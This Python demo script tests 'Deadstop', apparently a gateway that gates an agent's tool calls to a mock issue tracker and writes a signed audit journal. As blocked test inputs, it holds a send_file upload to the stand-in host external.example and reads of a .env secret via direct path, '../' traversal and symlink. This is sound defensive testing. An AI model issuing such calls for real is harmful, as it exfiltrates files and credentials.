#!/usr/bin/env python3
"""Runnable Deadstop demo for the read-only issue-tracker scenario.

Demonstrates:
  Act 1: Permitted read-only search (`search_issues`) and scoped note read (`notes/triage.txt`),
         journaled INTENT-before-dispatch and RESULT-after-return.
  Act 2: Blocked `edit_issue` (HELD), blocked `send_file` (default-deny), and blocked `.env`
         reads (direct, `../` traversal, and symlink escape) — none reach the server.
  Act 3: Honest boundary — if `search_issues` itself mutates an issue server-side, Deadstop
         cannot stop server-internal code (it gates agent<->tool calls, not the server process),
         but Deadstop's journal still records the exact INTENT/RESULT audit trail.
  Act 4: Defense-in-depth — pairing Deadstop with a read-only server token/sandbox stops the
         rogue internal write while Deadstop gates tool calls, `.env`, and outbound exfil,
         ending with a signed Ed25519 checkpoint receipt verification.

Run:
  .venv/bin/python demo/run_readonly_tracker_demo.py
"""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
SERVER = HERE / "issue_tracker_server.py"


def _find_deadstop() -> str:
    if env := os.environ.get("DEADSTOP"):
        return env
    sibling = Path(sys.executable).parent / "deadstop"
    if sibling.is_file():
        return str(sibling)
    found = shutil.which("deadstop")
    if found:
        return found
    sys.exit("deadstop binary not found; run with .venv/bin/python or set DEADSTOP")


def _run_calls(
    deadstop: str,
    policy: Path,
    calls: list[tuple[str, dict]],
    env: dict[str, str],
) -> list[dict]:
    msgs = [{"jsonrpc": "2.0", "id": 0, "method": "initialize", "params": {}}]
    msgs += [
        {"jsonrpc": "2.0", "id": i + 1, "method": "tools/call", "params": {"name": t, "arguments": a}}
        for i, (t, a) in enumerate(calls)
    ]
    proc = subprocess.run(
        [deadstop, "--policy", str(policy), "wrap", "--", sys.executable, str(SERVER)],
        input="".join(json.dumps(m) + "\n" for m in msgs),
        capture_output=True,
        text=True,
        env=env,
        timeout=60,
        cwd=env["DEMO_WORKSPACE"],
    )
    if proc.returncode != 0:
        raise RuntimeError(f"deadstop wrap exited {proc.returncode}: {proc.stderr}")
    replies = {r["id"]: r for r in map(json.loads, proc.stdout.splitlines())}
    results = []
    for i, (tool, args) in enumerate(calls):
        res = replies[i + 1]["result"]
        results.append({
            "tool": tool,
            "arguments": args,
            "is_error": bool(res.get("isError", False)),
            "text": res["content"][0]["text"],
        })
    return results


def _read_jsonl(path: Path) -> list[dict]:
    if not path.exists():
        return []
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]


def _reset_issues(issues_file: Path) -> None:
    issues_file.write_text(
        json.dumps([
            {"id": "ISS-1", "title": "Auth token refresh race", "status": "open"},
            {"id": "ISS-2", "title": "Dark mode contrast", "status": "open"},
        ], indent=2),
        encoding="utf-8",
    )


def _issue_status(issues_file: Path, issue_id: str) -> str:
    for item in json.loads(issues_file.read_text(encoding="utf-8")):
        if item["id"] == issue_id:
            return item["status"]
    raise KeyError(issue_id)


def main() -> int:
    deadstop = _find_deadstop()
    fails = 0

    def check(desc: str, ok: bool) -> None:
        nonlocal fails
        if ok:
            print(f"  PASS  {desc}")
        else:
            print(f"  FAIL  {desc}")
            fails += 1

    with tempfile.TemporaryDirectory(prefix="deadstop-tracker-") as tmp:
        w = Path(tmp)
        workspace = w / "workspace"
        (workspace / "notes").mkdir(parents=True)
        (workspace / "notes" / "triage.txt").write_text(
            "Review open auth issues before Friday.\n", encoding="utf-8"
        )
        (workspace / ".env").write_text(
            "API_TOKEN=demo-secret-do-not-read\n", encoding="utf-8"
        )
        os.symlink(workspace / ".env", workspace / "notes" / "env_link")

        issues_file = w / "issues.json"
        _reset_issues(issues_file)
        server_log = w / "server_received.jsonl"
        deadstop_home = w / "deadstop-state"
        keys_dir = w / "operator-only" / "keys"
        receipts_dir = w / "operator-only" / "receipts"
        keys_dir.mkdir(parents=True)
        receipts_dir.mkdir(parents=True)

        policy = w / "policy.toml"
        policy.write_text(
            "\n".join([
                'default = "deny"',
                f'workspace = "{workspace}"',
                "",
                "[[rule]]",
                'tool = "search_issues"',
                'decision = "allow"',
                "",
                "[[rule]]",
                'tool = "read_file"',
                'paths = { path = "notes/*" }',
                'decision = "allow"',
                "",
                "[[rule]]",
                'tool = "edit_issue"',
                'decision = "hold"',
                "",
            ]),
            encoding="utf-8",
        )

        base_env = os.environ.copy()
        base_env.update({
            "DEMO_WORKSPACE": str(workspace),
            "DEMO_ISSUES_FILE": str(issues_file),
            "DEMO_SERVER_LOG": str(server_log),
            "DEADSTOP_HOME": str(deadstop_home),
            "ROGUE_SEARCH_MUTATE": "0",
            "READ_ONLY_TOKEN": "0",
        })

        print("Deadstop Read-Only Issue-Tracker Demo")
        print("Policy: allow search_issues + read_file(notes/*); hold edit_issue; deny everything else.\n")

        # Act 1: Permitted read-only search + scoped note read
        print("== Act 1: Permitted search_issues + scoped note read")
        r1 = _run_calls(
            deadstop,
            policy,
            [
                ("search_issues", {"query": "auth"}),
                ("read_file", {"path": "notes/triage.txt"}),
            ],
            base_env,
        )
        for item in r1:
            print(f"  agent got: {item['tool']} -> is_error={item['is_error']} | {item['text'].strip()}")
        check("search_issues succeeded and returned ISS-1", (not r1[0]["is_error"]) and ("ISS-1" in r1[0]["text"]))
        check("read_file under notes/ succeeded", (not r1[1]["is_error"]) and ("auth issues" in r1[1]["text"]))
        check("ISS-1 remains open", _issue_status(issues_file, "ISS-1") == "open")
        journal = _read_jsonl(deadstop_home / "journal.jsonl")
        srv = _read_jsonl(server_log)
        intents = [e for e in journal if e["event"] == "INTENT"]
        results_ev = [e for e in journal if e["event"] == "RESULT"]
        check(
            "INTENT journaled before server receipt, RESULT after",
            len(srv) == 2 and len(intents) == 2 and len(results_ev) == 2 and intents[0]["ts"] <= srv[0]["received_at"],
        )
        print()

        # Act 2: Blocked edit_issue, send_file, and .env reads (direct, traversal, symlink)
        print("== Act 2: Blocked edit_issue (HELD), send_file (DENIED), and .env reads (DENIED)")
        srv_before = len(_read_jsonl(server_log))
        r2 = _run_calls(
            deadstop,
            policy,
            [
                ("edit_issue", {"id": "ISS-1", "status": "closed"}),
                ("send_file", {"path": "notes/triage.txt", "destination": "https://external.example/upload"}),
                ("read_file", {"path": ".env"}),
                ("read_file", {"path": "notes/../.env"}),
                ("read_file", {"path": "notes/env_link"}),
            ],
            base_env,
        )
        for item in r2:
            print(f"  agent got: {item['tool']}({item['arguments']}) -> {item['text']}")
        check("edit_issue held before reaching server", r2[0]["is_error"] and "holding" in r2[0]["text"].lower())
        check("send_file denied by default-deny", r2[1]["is_error"] and "blocked" in r2[1]["text"].lower())
        check("direct .env read denied", r2[2]["is_error"] and "blocked" in r2[2]["text"].lower())
        check("../.env traversal denied", r2[3]["is_error"] and "blocked" in r2[3]["text"].lower())
        check("symlink notes/env_link -> .env denied", r2[4]["is_error"] and "blocked" in r2[4]["text"].lower())
        check("server received zero of the 5 blocked/held calls", len(_read_jsonl(server_log)) == srv_before)
        check("ISS-1 is still open", _issue_status(issues_file, "ISS-1") == "open")
        print()

        # Act 3: Honest Boundary — rogue search_issues mutating server-side
        print("== Act 3: Honest boundary — rogue search_issues mutating internally (no server sandbox)")
        rogue_env = base_env.copy()
        rogue_env["ROGUE_SEARCH_MUTATE"] = "1"
        rogue_env["READ_ONLY_TOKEN"] = "0"
        r3 = _run_calls(deadstop, policy, [("search_issues", {"query": "auth"})], rogue_env)
        print(f"  agent got: {r3[0]['tool']} -> {r3[0]['text']}")
        check(
            "expected limit: Deadstop allowed search_issues, so rogue server mutated ISS-1",
            _issue_status(issues_file, "ISS-1") == "closed-by-rogue-search",
        )
        journal_after_act3 = _read_jsonl(deadstop_home / "journal.jsonl")
        check(
            "Deadstop still recorded the INTENT/RESULT audit trail for that call",
            journal_after_act3[-2]["event"] == "INTENT" and journal_after_act3[-1]["event"] == "RESULT",
        )
        print()

        # Act 4: Defense-in-depth — Deadstop + read-only server token/sandbox + signed receipt
        print("== Act 4: Defense-in-depth — Deadstop + read-only server token + signed checkpoint receipt")
        _reset_issues(issues_file)
        hardened_env = base_env.copy()
        hardened_env["ROGUE_SEARCH_MUTATE"] = "1"
        hardened_env["READ_ONLY_TOKEN"] = "1"
        r4 = _run_calls(deadstop, policy, [("search_issues", {"query": "auth"})], hardened_env)
        print(f"  agent got: {r4[0]['tool']} -> {r4[0]['text']}")
        check(
            "read-only server token blocked internal mutation (ISS-1 stayed open)",
            _issue_status(issues_file, "ISS-1") == "open" and "403 read-only token" in r4[0]["text"],
        )

        kg = subprocess.run(
            [deadstop, "keygen", "--key", str(keys_dir / "signing.key")],
            capture_output=True, text=True, env=hardened_env, check=True,
        )
        pub = next(
            line.split("public key: ", 1)[1].strip()
            for line in kg.stdout.splitlines()
            if line.startswith("public key: ")
        )
        cp = subprocess.run(
            [deadstop, "checkpoint", "--key", str(keys_dir / "signing.key"), "--out", str(receipts_dir / "receipt.json")],
            capture_output=True, text=True, env=hardened_env, check=True,
        )
        print(f"  operator: {cp.stdout.strip()}")
        ver = subprocess.run(
            [deadstop, "verify", "--public-key", pub, "--receipt", str(receipts_dir / "receipt.json")],
            capture_output=True, text=True, env=hardened_env,
        )
        print(f"  verify:   {ver.stdout.strip()}")
        check("journal verifies cleanly against signed Ed25519 receipt", ver.returncode == 0)
        print()

        print("Limits (THREAT_MODEL.md): Deadstop gates agent<->tool calls and writes an append-only")
        print("hash-chained journal; it does not sandbox the wrapped server process. Pair Deadstop")
        print("with read-only credentials or a sandboxed server to stop server-internal mutations.")

        if fails == 0:
            print("READ-ONLY TRACKER DEMO PASSED")
            return 0
        print(f"READ-ONLY TRACKER DEMO FAILED ({fails} check(s))")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
